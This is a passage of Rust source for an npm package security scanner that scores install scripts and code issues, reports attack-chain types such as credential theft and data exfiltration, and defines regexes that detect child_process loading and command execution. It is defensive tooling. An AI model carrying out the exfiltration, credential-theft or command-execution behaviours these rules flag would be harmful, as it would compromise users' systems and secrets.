            RiskLevel::High
        } else if risk_score >= 30 {
            RiskLevel::Medium
        } else if risk_score >= 10 {
            RiskLevel::Low
        } else {
            RiskLevel::Safe
        }
    }

    fn calculate_and_assign_risk(&self, audit: &mut PackageAudit) {
        // Calculate risk score
        let mut risk_score = 0u32;

        for chain in &audit.behavioral_chains {
            risk_score += chain.risk_score;
        }

        let critical_source_issues = audit
            .source_code_issues
            .iter()
            .filter(|i| i.severity == IssueSeverity::Critical)
            .count();

        let warning_source_issues = audit
            .source_code_issues
            .iter()
            .filter(|i| i.severity == IssueSeverity::Warning)
            .count();

        risk_score += (critical_source_issues as u32) * 15;
        risk_score += (warning_source_issues as u32) * 5;
        risk_score += (audit.suspicious_patterns.len() as u32) * 8;

        if audit.has_scripts {
            let script_count = [&audit.preinstall, &audit.install, &audit.postinstall]
                .iter()
                .filter(|s| s.is_some())
                .count();
            risk_score += (script_count as u32) * 3;
        }

        audit.risk_score = risk_score;
        audit.risk_level = self.calculate_risk_level(audit);
    }

    pub fn display_audit_report(&self, audit: &PackageAudit) {
        self.display_audit_report_with_options(audit, true) // true por defecto
    }

    pub fn display_audit_report_with_options(&self, audit: &PackageAudit, full_report: bool) {
        println!(
            "\n{}",
            "═══════════════════════════════════════════".bright_blue()
        );
        println!(
            "{} {}",
            "📦 Package:".bright_cyan().bold(),
            audit.package_name.bright_white()
        );
        println!(
            "{} {} {} {}",
            "🛡️  Risk Level:".bright_cyan().bold(),
            audit.risk_level.color(),
            "│".bright_black(),
            format!("Score: {}", audit.risk_score).bright_white()
        );
        println!(
            "{}",
            "═══════════════════════════════════════════".bright_blue()
        );

        // PRIORITY: Show behavioral attack chains first (supply chain attacks)
        if !audit.behavioral_chains.is_empty() {
            println!(
                "\n{}",
                "🚨 SUPPLY CHAIN ATTACK PATTERNS DETECTED!".red().bold()
            );
            println!("{}", "─────────────────────────────────────────".red());

            for chain in &audit.behavioral_chains {
                let severity_marker = match chain.severity {
                    IssueSeverity::Critical => "🔴 CRITICAL",
                    IssueSeverity::Warning => "🟡 WARNING",
                    IssueSeverity::Info => "🔵 INFO",
                };

                println!(
                    "\n{} {} (Score: +{})",
                    severity_marker.red().bold(),
                    match chain.chain_type {
                        AttackChainType::DataExfiltration => "Data Exfiltration Chain",
                        AttackChainType::CredentialTheft => "Credential Theft Chain",
                        AttackChainType::RemoteCodeExecution => "Remote Code Execution Chain",
                        AttackChainType::Backdoor => "Backdoor Installation Chain",
                        AttackChainType::Cryptomining => "Cryptomining Chain",
                        AttackChainType::Obfuscation => "Heavy Obfuscation Chain",
                    }
                    .red(),
                    chain.risk_score.to_string().red().bold()
                );
                println!("  {}", chain.description.yellow());
                println!("  Evidence:");
                for evidence in &chain.evidence {
                    println!("    {} {}", "→".bright_black(), evidence.bright_white());
                }
            }
            println!("{}", "─────────────────────────────────────────".red());
        }

        if !audit.has_scripts {
            println!("\n{}", "✓ No install scripts found".green());
        } else {
            println!("\n{}", "📜 Install Scripts:".yellow().bold());

            if let Some(script) = &audit.preinstall {
                println!("  {} {}", "preinstall:".red().bold(), script.bright_white());
            }
            if let Some(script) = &audit.install {
                println!("  {} {}", "install:".red().bold(), script.bright_white());
            }
            if let Some(script) = &audit.postinstall {
                println!(
                    "  {} {}",
                    "postinstall:".red().bold(),
                    script.bright_white()
                );
            }

            if !audit.suspicious_patterns.is_empty() {
                println!("\n{}", "⚠️  Suspicious Patterns Detected:".red().bold());
                for pattern in &audit.suspicious_patterns {
                    println!("  {} {}", "•".red(), pattern.yellow());
                }
            }
        }

        // Display source code issues
        if !audit.source_code_issues.is_empty() {
            let critical_issues: Vec<_> = audit
                .source_code_issues
                .iter()
                .filter(|i| i.severity == IssueSeverity::Critical)
                .collect();

            let warning_issues: Vec<_> = audit
                .source_code_issues
                .iter()
                .filter(|i| i.severity == IssueSeverity::Warning)
                .collect();

            if !critical_issues.is_empty() {
                println!("\n{}", "🚨 CRITICAL Code Issues:".red().bold());

                let display_count = if full_report {
                    critical_issues.len()
                } else {
                    5
                };
                let issues_to_show = critical_issues.iter().take(display_count);

                for issue in issues_to_show {
                    println!(
                        "  {} {} ({}:{})",
                        "⚠".red().bold(),
                        issue.issue_type.red(),
                        issue.file_path.bright_black(),
                        issue.line_number
                    );
                    println!("    {}", issue.description.yellow());
                    if let Some(snippet) = &issue.code_snippet {
                        println!("    Code: {}", snippet.bright_black());
                    }
                }

                if !full_report && critical_issues.len() > 5 {
                    println!(
                        "  {} {} more critical issues... (use --full-report to see all)",
                        "...".bright_black(),
                        critical_issues.len() - 5
                    );
                }
            }

            if !warning_issues.is_empty() {
                println!("\n{}", "⚠️  Code Warnings:".yellow().bold());

                let display_count = if full_report { warning_issues.len() } else { 5 };
                let issues_to_show = warning_issues.iter().take(display_count);

                for issue in issues_to_show {
                    println!(
                        "  {} {} ({}:{})",
                        "•".yellow(),
                        issue.issue_type.yellow(),
                        issue.file_path.bright_black(),
                        issue.line_number
                    );
                }

                if !full_report && warning_issues.len() > 5 {
                    println!(
                        "  {} {} more warnings... (use --full-report to see all)",
                        "...".bright_black(),
                        warning_issues.len() - 5
                    );
                }
            }

            // Show summary statistics
            let total_issues = audit.source_code_issues.len();
            let info_issues = audit
                .source_code_issues
                .iter()
                .filter(|i| i.severity == IssueSeverity::Info)
                .count();

            println!("\n{}", "📊 Issue Summary:".bright_cyan().bold());
            println!(
                "  {} {} critical",
                "🚨".red(),
                critical_issues.len().to_string().red().bold()
            );
            println!(
                "  {} {} warnings",
                "⚠️".yellow(),
                warning_issues.len().to_string().yellow()
            );
            if info_issues > 0 {
                println!(
                    "  {} {} info",
                    "ℹ️".bright_blue(),
                    info_issues.to_string().bright_blue()
                );
            }
            println!(
                "  {} {} total issues",
                "📝".bright_white(),
                total_issues.to_string().bright_white().bold()
            );
        }

        println!(
            "\n{}",
            "═══════════════════════════════════════════".bright_blue()
        );
    }

    pub fn ask_confirmation(&self, audit: &PackageAudit) -> Result<bool> {
        use inquire::Confirm;

        if audit.risk_level == RiskLevel::Safe {
            return Ok(true);
        }

        let message = match audit.risk_level {
            RiskLevel::Low => "This package has install scripts. Continue?",
            RiskLevel::Medium => "This package has SUSPICIOUS patterns. Are you sure?",
            RiskLevel::High => "This package has HIGH RISK patterns. Really continue?",
            RiskLevel::Critical => "⚠️  CRITICAL RISK DETECTED! Continue anyway?",
            _ => "Continue with installation?",
        };

        let default =
            audit.risk_level != RiskLevel::Critical && audit.risk_level != RiskLevel::High;

        Confirm::new(message)
            .with_default(default)
            .prompt()
            .map_err(|e| anyhow!(e))
    }

    /// Scan dependencies that are already installed in the current project
    pub fn scan_installed_dependencies(
        &self,
        include_dev_dependencies: bool,
        max_depth: usize,
    ) -> Result<TransitiveScanResult> {
        use indicatif::{ProgressBar, ProgressStyle};

        let package_json_path = Path::new("package.json");
        if !package_json_path.exists() {
            return Err(anyhow!(
                "No package.json found in the current directory to audit"
            ));
        }

        let node_modules_root = Path::new("node_modules");
        if !node_modules_root.exists() {
            return Err(anyhow!(
                "node_modules directory not found. Run 'fnpm install' before auditing installed packages"
            ));
        }

        let package_json: Value = serde_json::from_str(&fs::read_to_string(package_json_path)?)?;
        let mut root_dependencies: Vec<String> = package_json
            .get("dependencies")
            .and_then(|d| d.as_object())
            .map(|deps| deps.keys().cloned().collect())
            .unwrap_or_default();

        if include_dev_dependencies {
            if let Some(dev_deps) = package_json
                .get("devDependencies")
                .and_then(|d| d.as_object())
            {
                root_dependencies.extend(dev_deps.keys().cloned());
            }
        }

        if root_dependencies.is_empty() {
            return Err(anyhow!("No dependencies found to audit"));
        }

        eprintln!("{}", "🔍 Auditing installed dependencies...".cyan().bold());
        eprintln!(
            "   {} {}",
            "Max depth:".bright_black(),
            max_depth.to_string().bright_white()
        );

        let pb = ProgressBar::new_spinner();
        pb.set_style(
            ProgressStyle::default_spinner()
                .template("{spinner:.cyan} {msg}")
                .unwrap()
                .tick_chars("⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"),
        );

        let mut result = TransitiveScanResult {
            total_packages: 0,
            scanned_packages: 0,
            high_risk_count: 0,
            medium_risk_count: 0,
            packages_with_scripts: 0,
            max_depth_reached: 0,
            package_audits: HashMap::new(),
        };

        let mut visited = HashSet::new();
        let mut to_scan: Vec<(String, usize, PathBuf)> = root_dependencies
            .into_iter()
            .map(|dep| (dep, 0, node_modules_root.to_path_buf()))
            .collect();

        while let Some((current_package, depth, parent_dir)) = to_scan.pop() {
            if visited.contains(&current_package) {
                continue;
            }
            visited.insert(current_package.clone());

            result.total_packages += 1;
            result.max_depth_reached = result.max_depth_reached.max(depth);

            let indent = "  ".repeat(depth);
            let arrow = if depth == 0 { "📦" } else { "↳" };
            pb.set_message(format!(
                "{}{} Scanning installed: {}",
                indent,
                arrow,
                current_package.bright_white()
            ));
            pb.tick();

            let package_path = match self.resolve_installed_package_path(
                node_modules_root,
                Some(&parent_dir),
                &current_package,
            ) {
                Some(path) => path,
                None => {
                    pb.println(format!(
                        "   {} {}",
                        "⚠".yellow(),
                        format!(
                            "Package {} not found in node_modules (skipping)",
                            current_package
                        )
                        .bright_black()
                    ));
                    continue;
                }
            };

            match self.audit_installed_package(&current_package, &package_path) {
                Ok(audit) => {
                    result.scanned_packages += 1;

                    if audit.has_scripts {
                        result.packages_with_scripts += 1;
                    }

                    match audit.risk_level {
                        RiskLevel::High | RiskLevel::Critical => result.high_risk_count += 1,
                        RiskLevel::Medium => result.medium_risk_count += 1,
                        _ => {}
                    }

                    if depth < max_depth {
                        for dep in &audit.dependencies {
                            to_scan.push((dep.clone(), depth + 1, package_path.clone()));
                        }
                    }

                    result.package_audits.insert(current_package.clone(), audit);
                }
                Err(e) => {
                    pb.println(format!(
                        "   {} Failed to scan {}: {}",
                        "⚠".yellow(),
                        current_package.bright_black(),
                        e.to_string().bright_black()
                    ));
                }
            }
        }

        pb.finish_and_clear();

        Ok(result)
    }

    /// Scan transitive dependencies with depth limit
    pub fn scan_transitive_dependencies(
        &self,
        package: &str,
        max_depth: usize,
    ) -> Result<TransitiveScanResult> {
        use indicatif::{ProgressBar, ProgressStyle};

        eprintln!("{}", "🔍 Scanning transitive dependencies...".cyan().bold());
        eprintln!(
            "   {} {}",
            "Max depth:".bright_black(),
            max_depth.to_string().bright_white()
        );

        let pb = ProgressBar::new_spinner();
        pb.set_style(
            ProgressStyle::default_spinner()
                .template("{spinner:.cyan} {msg}")
                .unwrap()
                .tick_chars("⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"),
        );

        let result = self.scan_transitive_with_progress(package, max_depth, &mut |event| {
            match event {
                ScanEvent::Scanning { package, depth, .. } => {
                    let indent = "  ".repeat(depth);
                    let arrow = if depth == 0 { "📦" } else { "↳" };
                    pb.set_message(format!(
                        "{}{} Scanning: {}",
                        indent,
                        arrow,
                        package.bright_white()
                    ));
                    pb.tick();
                }
                // pb.println is hidden when stderr is not a terminal;
                // warnings must reach scripts and the JSON report too.
                ScanEvent::Warning(message) => pb.suspend(|| crate::output::warn(message)),
            }
        });
        pb.finish_and_clear();
        result
    }

    /// [`Self::scan_transitive_dependencies`] without any output of its own:
    /// progress and warnings go to `on_event`, so a caller can draw them.
    /// Fails when the root package itself cannot be scanned.
    pub fn scan_transitive_with_progress(
        &self,
        package: &str,
        max_depth: usize,
        on_event: &mut dyn FnMut(ScanEvent<'_>),
    ) -> Result<TransitiveScanResult> {
        let mut result = TransitiveScanResult {
            total_packages: 0,
            scanned_packages: 0,
            high_risk_count: 0,
            medium_risk_count: 0,
            packages_with_scripts: 0,
            max_depth_reached: 0,
            package_audits: HashMap::new(),
        };

        let mut visited = HashSet::new();
        let mut to_scan = vec![(package.to_string(), 0)];

        while let Some((current_package, depth)) = to_scan.pop() {
            if depth > max_depth {
                result.max_depth_reached = result.max_depth_reached.max(depth - 1);
                continue;
            }

            result.max_depth_reached = result.max_depth_reached.max(depth);

            // Skip if already visited
            if visited.contains(&current_package) {
                continue;
            }

            visited.insert(current_package.clone());
            result.total_packages += 1;
            on_event(ScanEvent::Scanning {
                package: &current_package,
                depth,
                scanned: result.scanned_packages,
            });

            // Audit the package
            match self.audit_package_quiet(&current_package) {
                Ok(audit) => {
                    result.scanned_packages += 1;

                    // Update statistics
                    if audit.has_scripts {
                        result.packages_with_scripts += 1;
                    }

                    match audit.risk_level {
                        RiskLevel::High | RiskLevel::Critical => result.high_risk_count += 1,
                        RiskLevel::Medium => result.medium_risk_count += 1,
                        _ => {}
                    }

                    // Queue dependencies for scanning
                    if depth < max_depth {
                        for dep in &audit.dependencies {
                            to_scan.push((dep.clone(), depth + 1));
                        }
                    }

                    result.package_audits.insert(current_package.clone(), audit);
                }
                Err(e) if depth == 0 => {
                    // Nothing was audited: never report this as a pass.
                    return Err(e.context(format!("could not scan {current_package}")));
                }
                Err(e) => on_event(ScanEvent::Warning(format!(
                    "dependency {current_package} could not be scanned: {e}"
                ))),
            }
        }

        Ok(result)
    }

    /// Audit a package without verbose output (for batch scanning)
    fn audit_package_quiet(&self, package: &str) -> Result<PackageAudit> {
        // Install package in temp directory with --ignore-scripts (silently)
        self.install_in_sandbox_quiet(package)?;

        // Find and analyze the package.json
        let package_json_path = self.find_package_json(package)?;

        let mut audit = self.analyze_package_json(&package_json_path, package)?;

        // Scan source code (limited for performance)
        if let Some(package_dir) = package_json_path.parent() {
            self.scan_source_code(package_dir, &mut audit);
        }

        // Recalculate risk level
        self.calculate_and_assign_risk(&mut audit);

        Ok(audit)
    }

    /// Display transitive scan summary
    pub fn display_transitive_summary(&self, result: &TransitiveScanResult) {
        self.display_transitive_summary_impl(result)
    }

    pub fn display_transitive_summary_with_options(
        &self,
        result: &TransitiveScanResult,
        _full_report: bool, // Mantenido para compatibilidad pero siempre muestra todo
    ) {
        self.display_transitive_summary_impl(result)
    }

    fn display_transitive_summary_impl(&self, result: &TransitiveScanResult) {
        println!(
            "\n{}",
            "═══════════════════════════════════════════".bright_blue()
        );
        println!(
            "{}",
            "📊 TRANSITIVE DEPENDENCY SCAN SUMMARY".bright_cyan().bold()
        );
        println!(
            "{}",
            "═══════════════════════════════════════════".bright_blue()
        );

        println!(
            "\n{} {}",
            "Total packages found:".bright_white(),
            result.total_packages.to_string().bright_white().bold()
        );
        println!(
            "{} {}",
            "Successfully scanned:".bright_white(),
            result.scanned_packages.to_string().green().bold()
        );
        println!(
            "{} {}",
            "Maximum depth reached:".bright_white(),
            result.max_depth_reached.to_string().bright_white()
        );

        println!("\n{}", "Security Summary:".yellow().bold());
        println!(
            "  {} {}",
            "Packages with install scripts:".bright_white(),
            result.packages_with_scripts.to_string().yellow()
        );
        println!(
            "  {} {}",
            "High/Critical risk packages:".bright_white(),
            if result.high_risk_count > 0 {
                result.high_risk_count.to_string().red().bold()
            } else {
                result.high_risk_count.to_string().green()
            }
        );
        println!(
            "  {} {}",
            "Medium risk packages:".bright_white(),
            if result.medium_risk_count > 0 {
                result.medium_risk_count.to_string().yellow()
            } else {
                result.medium_risk_count.to_string().green()
            }
        );

        // Show high-risk packages
        if result.high_risk_count > 0 || result.medium_risk_count > 0 {
            if result.high_risk_count > 0 {
                println!("\n{}", "⚠️  HIGH RISK PACKAGES:".red().bold());

                let high_risk_packages: Vec<_> = result
                    .package_audits
                    .iter()
                    .filter(|(_, audit)| {
                        audit.risk_level == RiskLevel::High
                            || audit.risk_level == RiskLevel::Critical
                    })
                    .collect();

                for (pkg_name, audit) in high_risk_packages.iter() {
                    println!(
                        "  {} {} - {}",
                        "•".red(),
                        pkg_name.bright_white(),
                        audit.risk_level.color()
                    );

                    // Show all suspicious patterns
                    if !audit.suspicious_patterns.is_empty() {
                        for pattern in &audit.suspicious_patterns {
                            println!("    {} {}", "→".bright_black(), pattern.bright_black());
                        }
                    }

                    // Show all critical source code issues
                    let critical_issues: Vec<_> = audit
                        .source_code_issues
                        .iter()
                        .filter(|i| i.severity == IssueSeverity::Critical)
                        .collect();

                    if !critical_issues.is_empty() {
                        for issue in critical_issues.iter() {
                            println!(
                                "    {} {} ({}:{})",
                                "→".red(),
                                issue.issue_type.red(),
                                issue.file_path.bright_black(),
                                issue.line_number
                            );
                            println!("      {}", issue.description.bright_black());
                        }
                    }

                    // Show all warnings
                    let warning_issues: Vec<_> = audit
                        .source_code_issues
                        .iter()
                        .filter(|i| i.severity == IssueSeverity::Warning)
                        .collect();

                    if !warning_issues.is_empty() {
                        for issue in warning_issues.iter() {
                            println!(
                                "    {} {} ({}:{})",
                                "→".yellow(),
                                issue.issue_type.yellow(),
                                issue.file_path.bright_black(),
                                issue.line_number
                            );
                        }
                    }
                }
            }

            // Show medium-risk packages
            if result.medium_risk_count > 0 {
                println!("\n{}", "⚠️  MEDIUM RISK PACKAGES:".yellow().bold());

                let medium_risk_packages: Vec<_> = result
                    .package_audits
                    .iter()
                    .filter(|(_, audit)| audit.risk_level == RiskLevel::Medium)
                    .collect();

                for (pkg_name, audit) in medium_risk_packages.iter() {
                    println!(
                        "  {} {} - {}",
                        "•".yellow(),
                        pkg_name.bright_white(),
                        audit.risk_level.color()
                    );

                    // Show all suspicious patterns
                    if !audit.suspicious_patterns.is_empty() {
                        for pattern in &audit.suspicious_patterns {
                            println!("    {} {}", "→".bright_black(), pattern.bright_black());
                        }
                    }

                    // Show all issues
                    for issue in &audit.source_code_issues {
                        let (marker, color) = match issue.severity {
                            IssueSeverity::Critical => ("→", "red"),
                            IssueSeverity::Warning => ("→", "yellow"),
                            IssueSeverity::Info => ("→", "blue"),
                        };

                        println!(
                            "    {} {} ({}:{})",
                            marker.bright_black(),
                            match color {
                                "red" => issue.issue_type.red(),
                                "yellow" => issue.issue_type.yellow(),
                                _ => issue.issue_type.bright_blue(),
                            },
                            issue.file_path.bright_black(),
                            issue.line_number
                        );
                    }
                }
            }
        }

        // Show packages with LOW risk but with issues
        let low_risk_with_issues: Vec<_> = result
            .package_audits
            .iter()
            .filter(|(_, audit)| {
                audit.risk_level == RiskLevel::Low
                    && (!audit.source_code_issues.is_empty()
                        || !audit.suspicious_patterns.is_empty())
            })
            .collect();

        if !low_risk_with_issues.is_empty() {
            println!(
                "\n{}",
                "ℹ️  LOW RISK PACKAGES WITH ISSUES:".bright_blue().bold()
            );

            for (pkg_name, audit) in low_risk_with_issues.iter() {
                println!("  {} {}", "•".bright_blue(), pkg_name.bright_white());

                // Show all issues
                for issue in &audit.source_code_issues {
                    println!(
                        "    {} {} ({}:{})",
                        "→".bright_black(),
                        issue.issue_type.bright_black(),
                        issue.file_path.bright_black(),
                        issue.line_number
                    );
                }

                if !audit.suspicious_patterns.is_empty() {
                    for pattern in &audit.suspicious_patterns {
                        println!("    {} {}", "→".bright_black(), pattern.bright_black());
                    }
                }
            }
        }

        // Show summary of total issues
        let total_issues: usize = result
            .package_audits
            .values()
            .map(|audit| audit.source_code_issues.len() + audit.suspicious_patterns.len())
            .sum();

        if total_issues > 0 {
            println!(
                "\n{} Found {} total security issues across all packages.",
                "📊".bright_cyan(),
                total_issues.to_string().bright_white().bold()
            );
        }

        println!(
            "\n{}",
            "═══════════════════════════════════════════".bright_blue()
        );
    }

    /// Display main package details from transitive scan result
    pub fn display_main_package_from_transitive(
        &self,
        result: &TransitiveScanResult,
        main_package: &str,
        _full_report: bool, // Always shows all - kept for compatibility
    ) {
        if let Some(audit) = result.package_audits.get(main_package) {
            println!(
                "\n{}",
                "═══════════════════════════════════════════".bright_blue()
            );
            println!("{}", "📦 MAIN PACKAGE ANALYSIS".bright_cyan().bold());
            println!(
                "{}",
                "═══════════════════════════════════════════".bright_blue()
            );

            println!(
                "\n{} {}",
                "Package:".bright_white().bold(),
                main_package.bright_white()
            );
            println!(
                "{} {}",
                "Risk Level:".bright_white().bold(),
                audit.risk_level.color()
            );

            // Show scripts if present
            if audit.has_scripts {
                println!("\n{}", "📜 Install Scripts:".yellow().bold());
                if let Some(script) = &audit.preinstall {
                    println!("  {} {}", "preinstall:".red().bold(), script.bright_white());
                }
                if let Some(script) = &audit.install {
                    println!("  {} {}", "install:".red().bold(), script.bright_white());
                }
                if let Some(script) = &audit.postinstall {
                    println!(
                        "  {} {}",
                        "postinstall:".red().bold(),
                        script.bright_white()
                    );
                }
            }

            // Show ALL suspicious patterns
            if !audit.suspicious_patterns.is_empty() {
                println!("\n{}", "⚠️  Suspicious Patterns:".red().bold());
                for pattern in &audit.suspicious_patterns {
                    println!("  {} {}", "•".red(), pattern.yellow());
                }
            }

            // Show source code issues
            if !audit.source_code_issues.is_empty() {
                let critical_issues: Vec<_> = audit
                    .source_code_issues
                    .iter()
                    .filter(|i| i.severity == IssueSeverity::Critical)
                    .collect();

                let warning_issues: Vec<_> = audit
                    .source_code_issues
                    .iter()
                    .filter(|i| i.severity == IssueSeverity::Warning)
                    .collect();

                if !critical_issues.is_empty() {
                    println!("\n{}", "🚨 Critical Issues:".red().bold());
                    for issue in critical_issues.iter() {
                        println!(
                            "  {} {} ({}:{})",
                            "⚠".red().bold(),
                            issue.issue_type.red(),
                            issue.file_path.bright_black(),
                            issue.line_number
                        );
                        println!("    {}", issue.description.yellow());
                    }
                }

                if !warning_issues.is_empty() {
                    println!("\n{}", "⚠️  Warnings:".yellow().bold());
                    for issue in warning_issues.iter() {
                        println!(
                            "  {} {} ({}:{})",
                            "•".yellow(),
                            issue.issue_type.yellow(),
                            issue.file_path.bright_black(),
                            issue.line_number
                        );
                        println!("    {}", issue.description.bright_black());
                    }
                }

                // Show info issues too
                let info_issues: Vec<_> = audit
                    .source_code_issues
                    .iter()
                    .filter(|i| i.severity == IssueSeverity::Info)
                    .collect();

                if !info_issues.is_empty() {
                    println!("\n{}", "ℹ️  Info:".bright_blue().bold());
                    for issue in info_issues.iter() {
                        println!(
                            "  {} {} ({}:{})",
                            "•".bright_blue(),
                            issue.issue_type.bright_blue(),
                            issue.file_path.bright_black(),
                            issue.line_number
                        );
                    }
                }
            } else if !audit.has_scripts && audit.suspicious_patterns.is_empty() {
                println!(
                    "\n{}",
                    "✓ No security issues detected in main package".green()
                );
            }

            println!(
                "\n{}",
                "═══════════════════════════════════════════".bright_blue()
            );
        }
    }

    /// Export detailed audit report to JSON file
    pub fn export_audit_to_json(&self, audit: &PackageAudit, filename: &str) -> Result<()> {
        use std::fs;
        let json = serde_json::to_string_pretty(audit)?;
        fs::write(filename, json)?;
        eprintln!(
            "{} Detailed report exported to: {}",
            "✅".green(),
            filename.bright_white()
        );
        Ok(())
    }

    /// Export transitive scan results to JSON file
    pub fn export_transitive_to_json(
        &self,
        result: &TransitiveScanResult,
        filename: &str,
    ) -> Result<()> {
        use std::fs;
        let json = serde_json::to_string_pretty(result)?;
        fs::write(filename, json)?;
        eprintln!(
            "{} Detailed transitive scan report exported to: {}",
            "✅".green(),
            filename.bright_white()
        );
        Ok(())
    }

    /// Export transitive scan results to Markdown file (human-friendly)
    pub fn export_transitive_to_markdown(
        &self,
        result: &TransitiveScanResult,
        filename: &str,
    ) -> Result<()> {
        let timestamp = chrono::Local::now().format("%Y-%m-%d %H:%M:%S");
        let mut report = String::new();

        writeln!(report, "# FNPM Security Scan Report")?;
        writeln!(report)?;
        writeln!(report, "- Generated: {}", timestamp)?;
        writeln!(report, "- Total packages found: {}", result.total_packages)?;
        writeln!(
            report,
            "- Successfully scanned: {}",
            result.scanned_packages
        )?;
        writeln!(report, "- Max depth reached: {}", result.max_depth_reached)?;
        writeln!(
            report,
            "- Packages with install scripts: {}",
            result.packages_with_scripts
        )?;
        writeln!(
            report,
            "- High/Critical risk packages: {}",
            result.high_risk_count
        )?;
        writeln!(
            report,
            "- Medium risk packages: {}",
            result.medium_risk_count
        )?;

        writeln!(report, "\n## Summary")?;
        writeln!(
            report,
            "- High/Critical risk packages: {}",
            result.high_risk_count
        )?;
        writeln!(
            report,
            "- Medium risk packages: {}",
            result.medium_risk_count
        )?;
        writeln!(
            report,
            "- Packages with install scripts: {}",
            result.packages_with_scripts
        )?;

        // Helper to get risk label without colors
        let risk_label = |risk: &RiskLevel| match risk {
            RiskLevel::Safe => "Safe",
            RiskLevel::Low => "Low",
            RiskLevel::Medium => "Medium",
            RiskLevel::High => "High",
            RiskLevel::Critical => "Critical",
        };

        // High/Critical section
        let mut high_risk_packages: Vec<_> = result
            .package_audits
            .iter()
            .filter(|(_, audit)| {
                audit.risk_level == RiskLevel::High || audit.risk_level == RiskLevel::Critical
            })
            .collect();
        high_risk_packages.sort_by_key(|(name, _)| *name);

        if !high_risk_packages.is_empty() {
            writeln!(report, "\n## High & Critical Risk Packages")?;
            for (pkg_name, audit) in high_risk_packages {
                writeln!(
                    report,
                    "\n### {} (Risk: {})",
                    pkg_name,
                    risk_label(&audit.risk_level)
                )?;

                if audit.has_scripts {
                    writeln!(report, "- Install scripts: yes")?;
                }
                if !audit.suspicious_patterns.is_empty() {
                    writeln!(report, "- Suspicious patterns:")?;
                    for pattern in &audit.suspicious_patterns {
                        writeln!(report, "  - {}", pattern)?;
                    }
                }

                if !audit.source_code_issues.is_empty() {
                    writeln!(report, "- Code issues:")?;
                    for issue in &audit.source_code_issues {
                        writeln!(
                            report,
                            "  - [{}] {} ({}:{}) - {}",
                            match issue.severity {
                                IssueSeverity::Critical => "Critical",
                                IssueSeverity::Warning => "Warning",
                                IssueSeverity::Info => "Info",
                            },
                            issue.issue_type,
                            issue.file_path,
                            issue.line_number,
                            issue.description
                        )?;
                    }
                }
            }
        }

        // Medium section
        let mut medium_risk_packages: Vec<_> = result
            .package_audits
            .iter()
            .filter(|(_, audit)| audit.risk_level == RiskLevel::Medium)
            .collect();
        medium_risk_packages.sort_by_key(|(name, _)| *name);

        if !medium_risk_packages.is_empty() {
            writeln!(report, "\n## Medium Risk Packages")?;
            for (pkg_name, audit) in medium_risk_packages {
                writeln!(
                    report,
                    "\n### {} (Risk: {})",
                    pkg_name,
                    risk_label(&audit.risk_level)
                )?;

                if audit.has_scripts {
                    writeln!(report, "- Install scripts: yes")?;
                }
                if !audit.suspicious_patterns.is_empty() {
                    writeln!(report, "- Suspicious patterns:")?;
                    for pattern in &audit.suspicious_patterns {
                        writeln!(report, "  - {}", pattern)?;
                    }
                }

                if !audit.source_code_issues.is_empty() {
                    writeln!(report, "- Code issues:")?;
                    for issue in &audit.source_code_issues {
                        writeln!(
                            report,
                            "  - [{}] {} ({}:{})",
                            match issue.severity {
                                IssueSeverity::Critical => "Critical",
                                IssueSeverity::Warning => "Warning",
                                IssueSeverity::Info => "Info",
                            },
                            issue.issue_type,
                            issue.file_path,
                            issue.line_number
                        )?;
                    }
                }
            }
        }

        // Low risk but with issues
        let mut low_risk_with_issues: Vec<_> = result
            .package_audits
            .iter()
            .filter(|(_, audit)| {
                audit.risk_level == RiskLevel::Low
                    && (!audit.source_code_issues.is_empty()
                        || !audit.suspicious_patterns.is_empty())
            })
            .collect();
        low_risk_with_issues.sort_by_key(|(name, _)| *name);

        if !low_risk_with_issues.is_empty() {
            writeln!(report, "\n## Low Risk Packages With Findings")?;
            for (pkg_name, audit) in low_risk_with_issues {
                writeln!(report, "\n### {} (Risk: Low)", pkg_name)?;

                if !audit.suspicious_patterns.is_empty() {
                    writeln!(report, "- Suspicious patterns:")?;
                    for pattern in &audit.suspicious_patterns {
                        writeln!(report, "  - {}", pattern)?;
                    }
                }

                if !audit.source_code_issues.is_empty() {
                    writeln!(report, "- Code issues:")?;
                    for issue in &audit.source_code_issues {
                        writeln!(
                            report,
                            "  - [{}] {} ({}:{})",
                            match issue.severity {
                                IssueSeverity::Critical => "Critical",
                                IssueSeverity::Warning => "Warning",
                                IssueSeverity::Info => "Info",
                            },
                            issue.issue_type,
                            issue.file_path,
                            issue.line_number
                        )?;
                    }
                }
            }
        }

        fs::write(filename, report)?;
        eprintln!(
            "{} Detailed transitive scan report exported to: {}",
            "✅".green(),
            filename.bright_white()
        );
        Ok(())
    }
}

impl Drop for SecurityScanner {
    fn drop(&mut self) {
        // Cleanup temp directory
        let _ = fs::remove_dir_all(&self.temp_dir);
    }
}

/// Keep one chain per type, the highest-scoring one.
///
/// Chains are detected after the install scripts and again for every file the
/// line-based fallback analyses, so the same chain can be found several times;
/// counting it more than once would inflate the risk score.
fn dedup_chains(chains: &mut Vec<BehavioralChain>) {
    let mut kept: Vec<BehavioralChain> = Vec::with_capacity(chains.len());
    for chain in chains.drain(..) {
        match kept.iter_mut().find(|k| k.chain_type == chain.chain_type) {
            Some(existing) if existing.risk_score < chain.risk_score => *existing = chain,
            Some(_) => {}
            None => kept.push(chain),
        }
    }
    *chains = kept;
}

// ---------------------------------------------------------------------------
// Line-based fallback helpers (files `oxc` cannot fully parse)
// ---------------------------------------------------------------------------

/// The rule an issue type belongs to, for rules both the AST analyzer and the
/// line-based fallback check. `None` for fallback-only heuristics.
fn ast_rule_category(issue_type: &str) -> Option<&'static str> {
    match issue_type {
        "command_execution" | "possible_command_execution" | "System command execution" => {
            Some("command_execution")
        }
        "eval_usage" | "eval() usage" => Some("eval_usage"),
        "dynamic_function" | "Dynamic function creation" => Some("dynamic_function"),
        "child_process_import" | "Child process import" => Some("child_process_import"),
        _ => None,
    }
}

/// `'child_process'` / `"node:child_process"` / `` `child_process` ``.
const CP_SPECIFIER: &str = r#"['"`](?:node:)?child_process['"`]"#;

/// `require('child_process')`, its bundler aliases, or `import('child_process')`.
fn cp_load_pattern() -> String {
    format!(
        r"(?:\brequire|\b__require|\b__non_webpack_require__|\bimport)\s*\(\s*{CP_SPECIFIER}\s*\)"
    )
}

fn command_methods_pattern() -> String {
    format!(
        r"(?:{})\b",
        ast_security_analyzer::COMMAND_METHODS.join("|")
    )
}

struct FallbackRegexes {
    eval_call: regex::Regex,
    /// A line that loads child_process (CommonJS, dynamic or ESM import).
    child_process_load: regex::Regex,
    /// `require('child_process').exec(`
